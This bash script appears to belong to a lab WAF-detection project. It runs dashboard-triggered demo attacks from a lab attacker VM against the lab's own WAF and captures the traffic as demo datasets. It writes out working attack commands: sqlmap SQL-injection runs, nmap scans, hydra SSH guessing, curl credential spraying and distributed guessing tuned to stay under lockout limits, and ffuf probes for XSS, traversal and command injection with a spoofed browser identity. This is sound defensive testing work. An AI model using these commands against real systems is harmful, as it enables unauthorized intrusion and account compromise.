#!/bin/bash
# The actual dashboard demo-attack runner (ADR-046). Only ever invoked in the background by
# scripts/demo_control.sh — never run this by hand against anything but the lab's own ATK01
# and WAF01. It is the same procedure as docs/TEAM_ATTACK_QUICKSTART.md, with one fixed tool
# command per scenario (verified working, 2026-12-06), wrapped so a dashboard click can repeat
# it: fresh benign background, afw scenario begin/mark/end, the tool, dataset capture with
# purpose=demo (never test/validation/holdout — ml/run_evaluation.is_demo refuses it as
# evidence), then dataset validate.
#
# Deliberately NOT -e: one step failing (the tool exiting non-zero, a dataset WARN) must still
# let the script reach scenario end and update the state file, not abandon the run mid-way.
set -uo pipefail

REPO="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
SSH_CFG="$HOME/.config/afw/ssh_config"
STATE_DIR="$HOME/.config/afw/demo"
STATE_FILE="$STATE_DIR/state.json"
PY="$REPO/scripts/_demo_state.py"
mkdir -p "$STATE_DIR"

scenario="${1:?scenario id required}"
case "$scenario" in
  web-sqli-probe | net-portscan | net-ssh-guessing | web-content-discovery | web-bruteforce-login) ;;
  web-xss-probe | web-path-traversal | web-command-injection) ;;
  web-credential-spraying | web-distributed-guessing | web-catalog-scraping) ;;
  *)
    echo "demo_attack.sh: scenario not implemented: $scenario" >&2
    python3 "$PY" write "$STATE_FILE" \
      "{\"state\": \"error\", \"error\": $(python3 "$PY" escape "scenario not implemented: $scenario")}"
    exit 1
    ;;
esac

ssh_() { ssh -F "$SSH_CFG" -o ConnectTimeout=8 "$@"; }
put() { python3 "$PY" write "$STATE_FILE" "$1"; }
esc() { python3 "$PY" escape "$1"; }

# -- fresh, never-reused benign background addresses (10.77.20.200-.249, 2 per run) --------
NEXT_FILE="$STATE_DIR/next_addr"
[ -s "$NEXT_FILE" ] || echo 220 >"$NEXT_FILE"
n=$(cat "$NEXT_FILE")
[ "$n" -gt 249 ] && n=200
next=$((n + 2))
[ "$next" -gt 249 ] && next=200
echo "$next" >"$NEXT_FILE"
bg1="10.77.20.$n"
bg2="10.77.20.$((n + 1))"

# 0. The attacker VM must be up. The dashboard's Abort is the kill switch (it powers ATK01 OFF), and
#    a run on a stopped ATK01 would "succeed" in seconds with no attack traffic at all. Start it
#    (idempotent) and wait until it answers SSH; the state stays "starting" meanwhile.
ensure_atk01() {
  (cd "$REPO" && uv run --offline afw lab start ATK01 >/dev/null 2>&1) || true
  local i
  for i in $(seq 1 60); do
    ssh_ -o ConnectTimeout=4 atk01 'systemctl is-active afw-probe' >/dev/null 2>&1 && return 0
    sleep 4
  done
  return 1
}
if ! ensure_atk01; then
  put '{"state": "error", "error": "ATK01 did not come up (see afw lab status)"}'
  exit 1
fi

# 0b. A fresh attacker address for every run (10.77.10.100-199, never the same twice in a row), like
#     the fresh benign addresses above. The controller remembers an attacker (prior_activity raises
#     its risk, repeat offenders are escalated to a long block that needs a human), so re-using one
#     address would make a second demo within hours behave differently from the first. The attack
#     tool is unchanged: a /32 route to the WAF with "src <alias>" makes every tool use the alias.
NEXT_ATK="$STATE_DIR/next_atk"
[ -s "$NEXT_ATK" ] || echo 100 >"$NEXT_ATK"
a=$(cat "$NEXT_ATK")
{ [ "$a" -lt 100 ] || [ "$a" -gt 199 ]; } && a=100
echo $((a + 1)) >"$NEXT_ATK"
atk="10.77.10.$a"
attackers="$atk"

# The distributed attack uses eight addresses at once: a block from 10.77.10.200-247, rotated like the
# others. $atk (what the page follows) is the first of them.
if [ "$scenario" = web-distributed-guessing ]; then
  NEXT_BLOCK="$STATE_DIR/next_atk_block"
  b=$(cat "$NEXT_BLOCK" 2>/dev/null || echo 200)
  { [ "$b" -lt 200 ] || [ "$b" -gt 240 ]; } && b=200
  echo $((b + 8)) >"$NEXT_BLOCK"
  atk="10.77.10.$b"
  attackers=$(seq -s, -f '10.77.10.%.0f' "$b" $((b + 7)))
fi
if ! ssh_ atk01 "for ip in ${attackers//,/ }; do sudo ip addr add \$ip/24 dev ens3 2>/dev/null; done; \
  sudo ip route replace 10.77.30.10/32 via 10.77.10.1 dev ens3 src $atk"; then
  put '{"state": "error", "error": "could not give ATK01 a fresh attacker address"}'
  exit 1
fi
put "{\"state\": \"running\", \"scenario\": $(esc "$scenario"), \"attacker\": \"$atk\", \"benign\": [\"$bg1\", \"$bg2\"]}"

# 1. benign background on USR01 (v2 personas), 20 min, long enough for run + tail
scp -F "$SSH_CFG" "$REPO/traffic/benign_personas.py" usr01:/tmp/benign_personas_v2.py >/dev/null 2>&1
ssh_ usr01 "for ip in $bg1 $bg2; do
  sudo ip addr add \$ip/24 dev ens3 2>/dev/null
  AFW_MODE=personas AFW_PERSONA_SET=v2 AFW_SOURCES=\$ip AFW_DURATION=1200 AFW_SEED=\${ip##*.} \
    setsid nohup python3 /tmp/benign_personas_v2.py >/tmp/bg_\$ip.log 2>&1 </dev/null &
done" >/dev/null 2>&1

# 2. begin (operator "demo-trigger" -> generator string carries that marker, matched by
#    ml/run_evaluation.is_demo as a second, independent check alongside purpose=demo)
run_id=$(cd "$REPO" && uv run --offline afw scenario begin "$scenario" demo-trigger \
  --notes "dashboard demo attack; bg $bg1,$bg2" 2>/dev/null | head -1 | cut -d' ' -f1)
if [ -z "$run_id" ]; then
  put '{"state": "error", "error": "afw scenario begin failed"}'
  exit 1
fi
put "{\"state\": \"running\", \"scenario\": $(esc "$scenario"), \"run_id\": $(esc "$run_id"), \"attacker\": \"$atk\", \"benign\": [\"$bg1\", \"$bg2\"]}"

# 3. watchdog (only after begin: it exits at once when no run is active. Exits on its own once the
#    run ends; stops ATK01 if the run overruns its cap)
(cd "$REPO" && setsid nohup uv run --offline afw scenario watchdog \
  >"$STATE_DIR/watchdog.log" 2>&1 </dev/null & disown)

# ffuf names itself in every request and the WAF blocks that name (rule 913100) whatever the request
# does. A real attacker hides it, so these runs send a browser's name (sqlmap: --random-agent). What
# gets caught is then the attack, not the tool.
BROWSER='Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0'

# Probe strings (traffic/attack_payloads) tried in each query parameter, 2 requests/s, about 40 s.
probe_with() {
  scp -F "$SSH_CFG" "$REPO/traffic/attack_payloads/$1" "$REPO/traffic/attack_payloads/params.txt" \
    atk01:/tmp/ >/dev/null 2>&1
  ssh_ atk01 "timeout 120 ffuf -u 'https://10.77.30.10/cars?PARAM=PROBE' -H 'User-Agent: $BROWSER' -k -t 2 -rate 2 -mc all \
    -w /tmp/$1:PROBE -enc PROBE:urlencode -w /tmp/params.txt:PARAM" >/dev/null 2>&1 || true
}

# 4. the attack tool itself, from ATK01, against WAF01 only (docs/TEAM_ATTACK_QUICKSTART.md)
case "$scenario" in
  web-sqli-probe)
    ssh_ atk01 'timeout 280 sqlmap -u "https://10.77.30.10/cars?city=paris" --batch --level=5 \
      --risk=3 --random-agent --force-ssl --ignore-code=403 --tamper=space2comment \
      --technique=BEUST --output-dir=/tmp/sqlmap_demo' >/dev/null 2>&1 || true
    ;;
  net-portscan)
    ssh_ atk01 'sudo timeout 60 nmap -sS -Pn -p 443,22,80,3306 --max-retries 2 -T4 10.77.30.10;
      sudo timeout 60 nmap -sV -Pn -p 443,22,80,3306 --version-intensity 2 10.77.30.10' \
      >/dev/null 2>&1 || true
    ;;
  net-ssh-guessing)
    ssh_ atk01 "printf 'root\nadmin\ntest\n' >/tmp/users.txt
      printf 'password\n123456\nchangeme\nletmein\n' >/tmp/pass.txt
      timeout 60 hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 -w 3 ssh://10.77.30.10
      for i in \$(seq 1 40); do
        timeout 1 bash -c 'echo > /dev/tcp/10.77.30.10/22' 2>/dev/null
        sleep 0.5
      done" >/dev/null 2>&1 || true
    ;;
  web-bruteforce-login)
    # Password guessing at the app's JSON /login (verified 2026-12-07: wrong credentials answer 401).
    # 3 accounts x 30 guesses, one every 0.4 s, from ATK01 only, capped at 200 s.
    ssh_ atk01 'timeout 200 bash -c '"'"'for u in admin test root; do for n in $(seq 1 30); do
        curl -sk -m 5 -o /dev/null -X POST -H "Content-Type: application/json" \
          -d "{\"username\":\"$u\",\"password\":\"guess$n\"}" https://10.77.30.10/login
        sleep 0.4
      done; done'"'"'' >/dev/null 2>&1 || true
    ;;
  web-content-discovery)
    ssh_ atk01 "timeout 240 ffuf -u https://10.77.30.10/FUZZ -H 'User-Agent: $BROWSER' \
      -w /home/afw/wordlists/content/common.txt -k -t 20 -rate 30 -mc all" >/dev/null 2>&1 || true
    ;;
  web-xss-probe) probe_with xss.txt ;;
  web-path-traversal) probe_with traversal.txt ;;
  web-command-injection) probe_with command.txt ;;
  web-credential-spraying)
    # Two common passwords tried across twelve accounts: no single account fails often.
    ssh_ atk01 'timeout 120 bash -s' >/dev/null 2>&1 <<'ATTACK' || true
for p in Winter2026 Password1; do
  for u in admin root test info support sales manager office backup guest webmaster accounts; do
    curl -sk -m 5 -o /dev/null -X POST -H 'Content-Type: application/json' \
      -d "{\"username\":\"$u\",\"password\":\"$p\"}" https://10.77.30.10/login
    sleep 2
  done
done
ATTACK
    ;;
  web-distributed-guessing)
    # One account, eight addresses, four guesses each: every address stays under the per-address limit
    # of five failures (docs/engineering/DISTRIBUTED_GUESSING.md).
    ssh_ atk01 "timeout 120 bash -s ${attackers//,/ }" >/dev/null 2>&1 <<'ATTACK' || true
for ip in "$@"; do
  (for n in 1 2 3 4; do
    curl -sk -m 5 -o /dev/null --interface "$ip" -X POST -H 'Content-Type: application/json' \
      -d "{\"username\":\"admin\",\"password\":\"guess-$ip-$n\"}" https://10.77.30.10/login
    sleep 8
  done) &
  sleep 0.5
done
wait
ATTACK
    ;;
  web-catalog-scraping)
    # Harvests the public catalogue: every request is valid, so no rule or signature matches. Only the
    # behaviour is unusual, which by design is watched, not blocked (ADR-047).
    ssh_ atk01 "for i in \$(seq 12); do seq 1 40; done >/tmp/car_ids.txt
      timeout 120 ffuf -u https://10.77.30.10/cars/FUZZ -H 'User-Agent: $BROWSER' \
        -w /tmp/car_ids.txt -k -t 3 -rate 6 -mc all" >/dev/null 2>&1 || true
    ;;
esac

ssh_ atk01 "sudo ip route del 10.77.30.10/32 2>/dev/null" >/dev/null 2>&1 || true

# 5. end, benign tail, capture (purpose=demo — never evidence), validate
(cd "$REPO" && uv run --offline afw scenario end "$run_id") >/dev/null 2>&1
put "{\"state\": \"capturing\", \"scenario\": $(esc "$scenario"), \"run_id\": $(esc "$run_id"), \"benign\": [\"$bg1\", \"$bg2\"]}"
sleep "${AFW_DEMO_TAIL_S:-300}" # shortened only by scripts/measure_demo_attacks.py

manifest="/tmp/${run_id}.json"
(cd "$REPO" && uv run --offline afw scenario manifest "$run_id" "$manifest" \
  --benign "$bg1,$bg2" --attacker "$attackers") >/dev/null 2>&1
scp -F "$SSH_CFG" "$manifest" ctrl01:/tmp/ >/dev/null 2>&1

dataset_id="demo-${scenario#*-}-$(date -u +%Y%m%d)-$$"
ssh_ ctrl01 "
sudo chmod 644 /tmp/$(basename "$manifest")
sudo -u afwctl env -C /var/lib/afw AFW_CONFIG=/etc/afw/lab.yaml AFW_DATA_DIR=/var/lib/afw \
  AFW_API_TOKENS_FILE=/etc/afw/secrets/api_tokens.yaml /opt/afw/venv/bin/afw dataset capture \
  '$dataset_id' --manifest '/tmp/$(basename "$manifest")' --purpose demo
sudo -u afwctl env -C /var/lib/afw AFW_CONFIG=/etc/afw/lab.yaml AFW_DATA_DIR=/var/lib/afw \
  AFW_API_TOKENS_FILE=/etc/afw/secrets/api_tokens.yaml /opt/afw/venv/bin/afw dataset validate \
  '$dataset_id'
" >"$STATE_DIR/last_capture.log" 2>&1

put "{\"state\": \"done\", \"scenario\": $(esc "$scenario"), \"run_id\": $(esc "$run_id"), \"dataset_id\": $(esc "$dataset_id"), \"benign\": [\"$bg1\", \"$bg2\"], \"note\": \"purpose=demo: never counted as scorecard evidence\"}"
